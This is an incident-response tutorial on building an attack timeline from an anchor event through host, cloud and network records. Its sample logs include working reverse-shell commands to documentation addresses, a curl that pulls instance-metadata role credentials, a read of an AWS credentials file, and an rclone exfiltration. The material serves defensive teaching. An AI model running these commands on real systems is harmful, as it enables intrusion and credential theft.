## From Anchor Event to Timeline

### Advance Organizer

**Goal.** Start from one suspicious record and build a time-ordered chain of what led to it and what followed, with a record behind every link.

**What you bring**

- **Pivot keys (ch04.it03):** a value such as an issued key ID, process key, session ID or file path that appears in two records and lets you move from one to the other.
- **Process trees (ch01.it06):** you can rebuild parent and child relationships from shuffled events using process ID (PID), parent PID and start time.

**When this applies.** You have one record worth worrying about, plus logs from several sources, and you don't yet know how it happened or what else it led to.

**Three new terms**

- **Anchor event:** the specific record you start from. It has an exact time and at least one value you can search on. It is your starting point *in the investigation*, which may be far from the start of the intrusion.
- **Backward trace to cause:** repeatedly asking, "Which earlier record produced the process, credential or file that this record used?"
- **Forward trace to impact:** repeatedly asking, "Which later records used what this record produced?"

> [!question] Entry Prediction  
> An alert fires on a `CreateAccessKey` call (someone created a new long-term key) made at 03:12:40 using a temporary credential. A teammate says, "The intrusion began around 03:12. Pull logs from 03:00 onward." What will that search miss, and how can you know before running it?

> [!check]- Answer & Why  
> It can miss everything that made the call possible. A temporary credential must be **issued before it is used**, so at least one earlier step exists, possibly long before 03:00. Whoever requested it needed an earlier credential or a foothold on a machine. An alert marks where a detection rule noticed something. It says nothing about when the activity began.

---

### Conceptual Why + Worked Example

#### Why tracing works

Every record **uses** some things and often **makes** others.

| Record | Uses | Makes |
| --- | --- | --- |
| Program start (`execve`) | the parent process | a new program image in a process |
| `AssumeRole` | the caller's key | a new temporary key |
| File write | the writing process | file contents |
| Program started by the scheduler | the scheduler's file | a process |

Going backward means finding who **made** what a record used. Going forward means finding who **used** what it made.

```mermaid
flowchart LR
    A["Earlier record"] -->|"made a value"| B["Anchor event"]
    B -->|"made a value"| C["Later record"]
    B -.->|"backward: who made what I used?"| A
    B -.->|"forward: who used what I made?"| C
```

A link needs a shared value or a stated, checkable reason. "These happened close together" is only a weak link.

#### The dump

Host `web-07` (cloud instance `i-0f3a9c`, address `10.0.4.17`) runs a web application. The program serving it, `gunicorn` (PID 2211), has been running since a deployment two days ago. All times are UTC on 2026-11-18.

Here is one raw Linux audit event. Its two lines share serial number `88412`, and the third argument is hex-encoded:

```text
type=SYSCALL msg=audit(1794969667.214:88412): arch=c000003e syscall=59 success=yes ppid=2211 pid=3190 auid=4294967295 uid=33 euid=33 ses=4294967295 comm="bash" exe="/usr/bin/bash" key="exec"
type=EXECVE msg=audit(1794969667.214:88412): argc=3 a0="bash" a1="-c" a2=62617368202D69203E26202F6465762F7463702F3230332E302E3131332E35302F34343320303E2631
```

Decoded, `a2` is `bash -i >& /dev/tcp/203.0.113.50/443 0>&1`, a reverse shell. The value `4294967295` means the login ID and session ID are **unset**, which is normal for a background service.

**Host records** (audit and eBPF sensor). Where a shell replaces itself with another program under the same PID, the extra `execve` line is left out.

| Ref | Time | What happened |
| --- | --- | --- |
| H1 | 02:41:07.214 | PID 3190 (parent 2211) runs the reverse shell command above |
| H2 | 02:41:07.219 | PID 3190 connects to `203.0.113.50:443` |
| H3 | 02:49:00.102 | PID 2211 (`gunicorn`) connects to `169.254.169.254:80` |
| H4 | 02:49:52.010 | PID 3207 (parent 3190) runs `curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/web-app-role` |
| H5 | 02:49:52.031 | PID 3207 connects to `169.254.169.254:80` |
| H6 | 02:53:30.400 | PID 3215 (parent 3190) runs `crontab -` |
| H7 | 02:53:30.415 | PID 3215 writes under `/var/spool/cron/crontabs/`, the file for user `www-data` (user ID 33) |
| H8 | 03:00:01.006 | PID 3302 (parent is a copy of the `cron` scheduler) runs `sh -c 'bash -c "bash -i >& /dev/tcp/198.51.100.23/443 0>&1"'` as user ID 33 |
| H9 | 03:00:01.015 | PID 3302 connects to `198.51.100.23:443` |

The address `169.254.169.254` is the **instance metadata service**, which hands the machine its role credentials.

**Cloud API audit records.** Key IDs are shortened.

| Ref | Time | Call | Key used (identity) | Source address | Key issued |
| --- | --- | --- | --- | --- | --- |
| C1 | 02:51:30 | `GetCallerIdentity` ("who am I?") | `ASIA-WEB1` (`web-app-role/i-0f3a9c`) | 203.0.113.50 | none |
| C2 | 02:58:05 | `AssumeRole` into `backup-admin`, session name `sync-job` | `ASIA-WEB1` | 203.0.113.50 | `ASIA-BKP2` |
| C3 | 03:05:12 | `ListBuckets` (list storage containers) | `ASIA-BKP2` | 203.0.113.50 | none |
| **C4** | **03:12:40** | **`CreateAccessKey` for user `svc-report`** | `ASIA-BKP2` | 203.0.113.50 | `AKIA-NEW3` |
| C5 | 03:20:10 | `GetCallerIdentity` | `AKIA-NEW3` | 198.51.100.23 | none |
| C6 | 03:21:02 | `ListBuckets` | `AKIA-NEW3` | 198.51.100.23 | none |

**Network flow records**

| Ref | Time | Flow |
| --- | --- | --- |
| N1 | 02:41:06.902 | Load balancer (a front door that forwards all visitors) `10.0.1.5` → `10.0.4.17:8000` |
| N2 | from 02:41:07 | `10.0.4.17` → `203.0.113.50:443`, 61 kB out, 4 kB in, no TLS ClientHello |

Logging of individual file-object reads in cloud storage (data events) is **off**. The alert was raised on C4 at 03:17:55, after log delivery delay.

#### Step 0: Choose the anchor

**C4** is a good anchor: it is a specific change, it has an exact time, and it carries two searchable keys (`ASIA-BKP2` used, `AKIA-NEW3` issued).

#### Step 1: Backward in the cloud

*Who made `ASIA-BKP2`?* C2 issued it.  
**Strong link:** the same key ID is in both records. This is the AssumeRole chain walk from ch02.it04.

#### Step 2: One more hop back

*Who made `ASIA-WEB1`?* No record here issued it to you. But the session name in its identity is an instance ID, `i-0f3a9c`, which is `web-07`.

Searching for **other uses of the same key** finds C1. The source `203.0.113.50` is not an address this company uses, so the machine's credential is being used off the machine.

#### Step 3: Cross from cloud to host

*On `web-07`, what contacted the metadata service before 02:51:30?* There are two candidates.

- **H3** is the web application itself. Its cloud library normally refreshes credentials this way.
- **H4 and H5** are `curl` under a shell under the web application, asking by name for `web-app-role`.

H4 is the better candidate. H2 shows that same shell connected to `203.0.113.50`, the address that used the key in C1.

Still label H4 → C1 a **weak link**. No host record contains the key value, so no record shows that these exact credentials left the machine. Note too that cloud network flow logs generally omit metadata service traffic, so only the host sensor could show H5.

#### Step 4: Backward on the host

H4's parent is PID 3190 (H1). H1's parent is PID 2211, `gunicorn`.

**Stop climbing here.** `gunicorn` is long-lived and handles every visitor. Going up to its parents explains how the web service started, not why it launched a shell. The useful question is what *input* reached it.

N1 arrived 312 milliseconds before H1. But the load balancer's address stands for every visitor (address translation ambiguity), so N1 is only a weak, time-based link. No web request log is in the dump.

So the **earliest well-supported record is H1**. Write down that the load balancer's request log is what could take you further.

#### Step 5: Forward from everything you found

Run forward from the anchor **and from every cause you discovered**.

- **From C4:** `AKIA-NEW3` appears in C5 and C6, from a *new* address. A search for `203.0.113.50` alone would miss both.
- **From C2:** `ASIA-BKP2` appears in C3 and C4.
- **From PID 3190:** H2, H4 and H6.
- **From the file written in H7:** H8 runs later. It is **not a child of PID 3190**, so walking the process tree would miss it.
- **From H8:** H9 connects to `198.51.100.23`, the same address seen in C5.

The H7 → H8 link needs a check: read the crontab file and confirm it contains H8's command.

Object reads can't be assessed, because data events are off. That does **not** mean nothing was read.

#### The assembled chain

Solid arrows are strong links (H7 → H8 assumes the file check passed). Dashed arrows are weak.

```mermaid
flowchart TD
    N1["N1 02:41:06 visitor traffic via load balancer"] -.->|"time only"| H1
    H1["H1-H2 02:41:07 web app starts reverse shell"] --> H4["H4-H5 02:49:52 shell requests role credentials"]
    H1 --> H6["H6-H7 02:53:30 shell rewrites crontab"]
    H4 -.->|"no key value on host"| C1["C1 02:51:30 web role key used off-instance"]
    C1 ---|"same key"| C2["C2 02:58:05 AssumeRole to backup-admin"]
    H6 -->|"crontab file"| H8["H8-H9 03:00:01 cron starts second shell"]
    C2 -->|"issued ASIA-BKP2"| C3["C3 03:05:12 lists buckets"]
    C2 -->|"issued ASIA-BKP2"| C4["C4 03:12:40 ANCHOR creates access key"]
    C4 -->|"issued AKIA-NEW3"| C5["C5-C6 03:20:10 new key used"]
```

The anchor happened **31 minutes 33 seconds after H1**. The first alert landed in the middle of the story.

#### The same walk as code

Each record lists the values it `uses` and `makes`. For example, C2 uses `key:ASIA-WEB1` and makes `key:ASIA-BKP2`. Process values stand for stable process keys (PID plus start time).

```python
SHARED = {"proc:web07/2211"}        # long-lived; everything passes through it

by_ref, made_by, used_by = {}, {}, {}   # three lookup indexes
for r in records:
    by_ref[r["ref"]] = r
    for v in r["makes"]:
        made_by.setdefault(v, []).append(r)   # who created v
    for v in r["uses"]:
        used_by.setdefault(v, []).append(r)   # who used v

why = {"C4": "anchor"}              # ref -> why it is in the chain
todo = [by_ref["C4"]]               # records still to expand
while todo:
    rec = todo.pop()
    for v in rec["uses"] + rec["makes"]:
        if v in SHARED:
            continue                # don't spread through shared things
        # made_by looks backward; used_by looks forward and sideways
        for other in made_by.get(v, []) + used_by.get(v, []):
            if other["ref"] not in why:
                why[other["ref"]] = (rec["ref"], v)   # evidence for the link
                todo.append(other)
```

Starting at C4, this finds C1, C2, C3, C5 and C6, then **stops**. No shared value connects the cloud records to the host. You add the H4 → C1 bridge yourself, mark it weak, and run the loop again from H4. The program follows exact values; you supply and label the judgment calls.

---

### Faded Example

Build server `build-03`. `CI runner` below means the long-lived program that runs every code build job. `npm install` downloads code packages and may run their setup scripts automatically.

| Ref | Time | Record |
| --- | --- | --- |
| F1 | 14:03:11 | PID 5090 (parent: CI runner, PID 4980) runs `npm install` |
| F2 | 14:03:19 | PID 5102 (parent 5090) runs `sh -c "node setup.js"` |
| F3 | 14:03:19 | PID 5103 (parent 5102) runs `node setup.js` |
| F4 | 14:03:22 | PID 5103 writes `/tmp/.c/s.py` |
| F5 | 14:03:23 | PID 5110 (parent 5103) runs `crontab -` |
| F6 | 14:03:23 | PID 5110 writes the crontab file for user `ci` |
| F7 | 14:20:01 | PID 5871 (parent: `cron`) runs `sh -c "python3 /tmp/.c/s.py"` |
| F8 | 14:20:01 | PID 5872 (parent 5871) runs `python3 /tmp/.c/s.py` |
| **F9** | **14:20:03** | **PID 5872 sends a DNS TXT query with a long encoded label under `t.metrics-cdn.example`; hundreds more follow** |
| F10 | 14:31:40 | PID 5901 (parent 5872) runs `cat /home/ci/.aws/credentials` |
| K1 | 14:45:02 | Cloud: `GetCallerIdentity` with key `AKIA-CI4` from `198.51.100.77` |

> [!question] Fill the missing steps  
> The anchor is F9, which looks like DNS tunneling.
>
> 1. *(done)* Backward: F9's process is PID 5872, started in F8.
> 2. *(done)* Backward: F8's parent is PID 5871 (F7), started by `cron`.
> 3. **You:** `cron` is shared. How do you continue backward from F7?
> 4. **You:** Continue until you should stop. Which record do you stop at, and why?
> 5. *(done)* Forward: PID 5872 started PID 5901 (F10).
> 6. **You:** How do you connect F10 to K1, and how strong is that link? Name one more forward search.

> [!check]- Answer & Why  
> **Step 3:** Follow the **file**. F7 comes from `ci`'s crontab, which F6 wrote. Read the file to confirm it holds F7's command. You can also follow the script: F8 ran `s.py`, which F4 wrote. Both lead to the F3 process tree. *Why:* a scheduled job's parent is the scheduler, so process ancestry cannot reach whoever set it up.
>
> **Step 4:** F6 → F5 → F3 → F2 → F1. Stop at the CI runner, which is long-lived and shared. F1 is 16 minutes 52 seconds before the anchor. `npm install` itself is routine; the unusual behavior begins in what it ran. The build job's package list, which isn't here, would be needed to find which package supplied `setup.js`.
>
> **Step 6:** Read the key ID inside the credentials file on `build-03`. If it is `AKIA-CI4`, you have a strong match for *which key* K1 used. That *this* read is how `198.51.100.77` got it remains weaker, because other processes or people may hold that file. Another forward search: all hosts for DNS queries under `t.metrics-cdn.example`, or all other cloud records using `AKIA-CI4`.

---

### Boundary Conditions & Failure Modes

**Searching by time alone does not scale.** Suppose your logs arrive at 300 events per second. A window of 5 minutes on each side of the anchor is 600 seconds, or $300 \times 600 = 180{,}000$ events. A key search for `ASIA-BKP2` returns three. Collecting more logs helps only if they carry fields you can join on.

| Where it breaks | What goes wrong | What to do |
| --- | --- | --- |
| PID reused | Two unrelated processes get joined | Use PID plus start time |
| Orphan reparented | The current parent isn't the creator | Use the parent recorded at creation |
| Login or session ID unset | Daemon activity can't be grouped by it | Use process lineage |
| Scheduled job, service or stored code | Process ancestry breaks | Follow the file or code change |
| Shared server, account or address | Forward trace pulls in everyone | Stop spreading there; require a narrower key |
| Clock skew | Two near-simultaneous records may be misordered | Treat their order as uncertain unless a key shows direction |
| Delivery delay | Recent cloud records aren't there yet | Rerun the searches |
| Missing sensor, data events off, lost events | An empty result looks reassuring | Say that you couldn't observe it |
| Attacker has root | Local logs may be altered | Prefer copies already sent off the host |

**Tracing and stopping the attacker.** You don't need a finished trace before stopping active harm (**containment**). But shutting down the host shouldn't be your reflex: it destroys the live processes and memory you may need. Cutting its network would break both shells while keeping more evidence, yet would **not** stop stolen cloud keys being used elsewhere. Your forward trace shows that keys need separate action.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Problem 1: Database host  
> Host `db-01`. A **bastion** is a shared server that staff log in through. `rclone` copies files to remote storage.
>
| Ref | Time | Record |
| --- | --- | --- |
| E1 | Nov 16 22:14:09 | PID 4120 (login ID 1001, session 31) writes `/home/deploy/.ssh/authorized_keys` |
| E2 | Nov 18 09:02:10 | SSH login as `deploy` from bastion `10.0.9.8`, key fingerprint `SHA256:Qx7…`, session 44 |
| E3 | 09:02:11 | PID 7655 runs `bash` (login ID 1003, session 44) |
| E4 | 09:05:30 | PID 7702 (parent 7655, session 44) runs `tar czf /tmp/d.tgz /var/lib/exports` |
| E5 | 09:11:00 | PID 7708 (parent `cron`, session 57) runs `tar czf /var/backups/nightly.tgz /var/lib/exports` |
| E6 | 09:11:58 | PID 7710 (parent 7655, session 44) runs `rclone copy /tmp/d.tgz store:x` |
| **E7** | **09:12:04** | **PID 7710 sends 2.1 GB out, 3 MB in, to `files.example.com`** |
| E8 | 09:40:02 | PID 7790 (parent 7655, session 44) runs `rm /tmp/d.tgz` |
>
> From E7: build the chain in both directions, label weak links, say where backward tracing stops, and list your next searches.

> [!check]- Answer & Why  
> **Backward:** E7 ← E6 (same process key) ← E3 (parent) ← E2 (session 44). E6 used `/tmp/d.tgz`, which E4's command was told to create. That link rests on the path, since no file-write record confirms it.
>
> **Forward and sideways:** session 44 ties E4, E6 and E8 together. Here the session ID is set and useful, unlike in the daemon case. E8 removes the archive.
>
> **Leave out E5:** it looks similar and is close in time, but it has a different session, parent and output file. No value links it to the chain.
>
> **E1 → E2 is weak.** E1 shows that the key file changed, not which key was added. Read the file for fingerprint `Qx7…`. Even a match wouldn't show that this particular write added it.
>
> **Stopping point:** E2 at 09:02:10 is the earliest strongly supported record; E1, about 35 hours earlier, is a weak candidate. The bastion hides who was behind E2, so you need its logs.
>
> **Next searches:** bastion login records; session 31 backward and forward; other hosts for fingerprint `Qx7…` and for connections to `files.example.com`.

> [!question] Problem 2 (transfer): No host, no process tree  
> A **serverless function** is code the cloud runs for you, here on a nightly schedule. It runs with a role, and its session name is the function's name. Logs of individual function runs are off.
>
| Ref | Time | Record |
| --- | --- | --- |
| T1 | Nov 17 16:20:01 | `GetFunction` (read) on `nightly-report`, long-term key `AKIA-DEV2`, from `203.0.113.99` |
| T2 | Nov 17 16:22:10 | `UpdateFunctionCode` on `nightly-report`, `AKIA-DEV2`, from `203.0.113.99` |
| **T3** | **Nov 20 04:00:03** | **`CreateAccessKey` for user `audit-bot` by `report-fn-role/nightly-report`; issues `AKIA-T9`** |
| T4 | Nov 20 04:06:30 | `ListUsers` with `AKIA-T9` from `198.51.100.8` |
>
> Trace from T3. Which record plays the role the crontab write played earlier? Where do you stop?

> [!check]- Answer & Why  
> **Backward:** T3's session name identifies the function, so search for changes to it before 04:00. **T2 plays the crontab role:** stored code that something else runs later, with no issued-key or parent link to T3. Confirm that no later update replaced it, then read the deployed code. Until then the link is weak.
>
> T1 shares T2's key and address, two minutes earlier.
>
> **Stop at `AKIA-DEV2`.** It is a long-term key, and these records don't show how the person at `203.0.113.99` got it. The earliest record, T1, is 2 days, 11 hours, 40 minutes and 2 seconds before the anchor.
>
> **Forward:** `AKIA-T9` leads to T4. Also run forward from `AKIA-DEV2`, because it may have changed **other** functions. This is the sibling branch you miss if you only trace forward from the anchor.

---

### Retention Anchors

**Decision triggers**

- You have an alert → call it the anchor, then ask what it **used** and what it **made**.
- You find a cause → trace **forward from that cause** too.
- The parent is a scheduler or service manager → follow the file or code that told it what to run.
- You reach something shared and long-lived → ask what input reached it, and don't spread through it.

**Rules that always hold**

- Every link has a record and a stated reason.
- Weak links stay labeled weak, even when the story sounds convincing.
- The earliest record you found is the earliest *you can support*, which may not be the true start.

**Error traps**

- Treating the first alert as the start of the intrusion.
- Treating "just before" as "caused".
- Searching one attacker address and calling the trace complete.
- Reading an empty result from a source that wasn't recording as "nothing happened".
